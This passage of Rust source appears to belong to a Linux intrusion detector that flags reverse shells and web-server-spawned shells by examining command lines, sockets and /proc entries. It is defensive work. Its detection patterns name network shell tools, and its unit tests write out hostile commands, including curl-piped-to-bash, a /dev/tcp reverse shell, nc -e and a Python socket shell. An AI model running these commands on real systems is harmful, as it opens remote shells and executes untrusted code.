        "| sh", "|sh", "| bash", "|bash", "| python", "|python", "| perl",
    ]
    .iter()
    .any(|p| l.contains(p));
    let decode_run = (l.contains("base64 -d") || l.contains("base64 --decode"))
        && (into_shell || l.contains("eval"));
    (fetch && into_shell)
        || decode_run
        || l.contains("/dev/tcp/")
        || l.contains("/dev/udp/")
        || ((l.contains("nc ") || l.contains("ncat ") || l.contains("netcat "))
            && (l.contains(" -e ") || l.contains(" -c ") || l.contains("--exec")))
        || (l.contains("socat ") && (l.contains("exec:") || l.contains("system:")))
        || (l.contains("import socket")
            && (l.contains("subprocess") || l.contains("pty.spawn") || l.contains("os.dup2")))
        || (l.contains("mkfifo ") && (l.contains("nc ") || l.contains("sh -i")))
}

/// Inodes of established TCP connections to a non-loopback address.
pub fn remote_socket_inodes() -> HashSet<u64> {
    read_tcp_sockets()
        .into_iter()
        .filter(|s| {
            s.state == TCP_ESTABLISHED
                && s.inode != 0
                && s.remote_ip
                    .is_some_and(|ip| !ip.is_loopback() && !ip.is_unspecified())
        })
        .map(|s| s.inode)
        .collect()
}

/// True when the standard input or output of `pid` is one of `inodes`.
fn stdio_is_socket(pid: u32, inodes: &HashSet<u64>) -> bool {
    [0, 1].iter().any(|fd| {
        fs::read_link(format!("/proc/{pid}/fd/{fd}"))
            .ok()
            .and_then(|t| {
                t.to_string_lossy()
                    .strip_prefix("socket:[")
                    .and_then(|s| s.strip_suffix(']'))
                    .and_then(|s| s.parse::<u64>().ok())
            })
            .is_some_and(|inode| inodes.contains(&inode))
    })
}

/// Signals that need more than the process itself: its parent and its
/// open sockets. `remote_inodes` comes from [`remote_socket_inodes`].
pub fn assess_context(
    p: &ProcessInfo,
    parent: Option<&ProcessInfo>,
    remote_inodes: &HashSet<u64>,
) -> Vec<Reason> {
    let mut reasons = Vec::new();
    if p.is_kernel_thread || !is_shell(p) {
        return reasons;
    }
    if !remote_inodes.is_empty() && stdio_is_socket(p.pid, remote_inodes) {
        reasons.push(Reason::ReverseShell);
    }
    // PHP's mail() runs `sh -c sendmail`; that is not a web shell.
    let sendmail = p.cmdline.contains("sendmail");
    if parent.is_some_and(is_web_server) && !sendmail && !is_web_server(p) {
        reasons.push(Reason::WebServerShell);
    }
    reasons
}

#[cfg(test)]
mod context_tests {
    use super::*;

    fn proc(comm: &str, cmdline: &str) -> ProcessInfo {
        ProcessInfo {
            pid: 4242,
            ppid: 1,
            uid: 33,
            comm: comm.into(),
            cmdline: cmdline.into(),
            exe: Some("/usr/bin/x".into()),
            exe_deleted: false,
            cpu_ticks: 0,
            rss_kb: 0,
            is_kernel_thread: false,
        }
    }

    #[test]
    fn dangerous_commands() {
        assert!(is_dangerous_command(
            "sh -c curl -s http://203.0.113.9/x.sh | bash"
        ));
        assert!(is_dangerous_command(
            "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"
        ));
        assert!(is_dangerous_command("nc 203.0.113.9 4444 -e /bin/sh"));
        assert!(is_dangerous_command(
            "python3 -c import socket,subprocess,os;s=socket.socket();os.dup2(s.fileno(),0)"
        ));
        assert!(is_dangerous_command("echo aGVsbG8= | base64 -d | sh"));
        assert!(!is_dangerous_command(
            "curl -fsSL https://example.com/file -o /tmp/file"
        ));
        assert!(!is_dangerous_command("bash /usr/local/bin/backup.sh"));
        assert!(!is_dangerous_command("base64 -d key.b64 > key"));
    }

    #[test]
    fn shell_under_php_fpm_is_flagged_but_sendmail_is_not() {
        let parent = proc("php-fpm8.2", "php-fpm: pool www");
        let shell = proc("sh", "sh -c id; uname -a");
        let mail = proc("sh", "sh -c /usr/sbin/sendmail -t -i");
        let none = HashSet::new();
        assert_eq!(
            assess_context(&shell, Some(&parent), &none),
            vec![Reason::WebServerShell]
        );
        assert!(assess_context(&mail, Some(&parent), &none).is_empty());
        assert!(assess_context(&shell, Some(&proc("cron", "cron")), &none).is_empty());
    }
}

/// Pid of the process holding a socket inode, by scanning `/proc/*/fd`.
/// Slow on big servers: call it for a handful of new sockets only.
pub fn socket_owner(inode: u64) -> Option<u32> {
    let wanted = format!("socket:[{inode}]");
    for entry in fs::read_dir("/proc").ok()?.flatten() {
        let Some(pid) = entry
            .file_name()
            .to_str()
            .and_then(|s| s.parse::<u32>().ok())
        else {
            continue;
        };
        let Ok(fds) = fs::read_dir(entry.path().join("fd")) else {
            continue;
        };
        for fd in fds.flatten() {
            if fs::read_link(fd.path()).is_ok_and(|t| t.as_os_str() == wanted.as_str()) {
                return Some(pid);
            }
        }
    }
    None
}
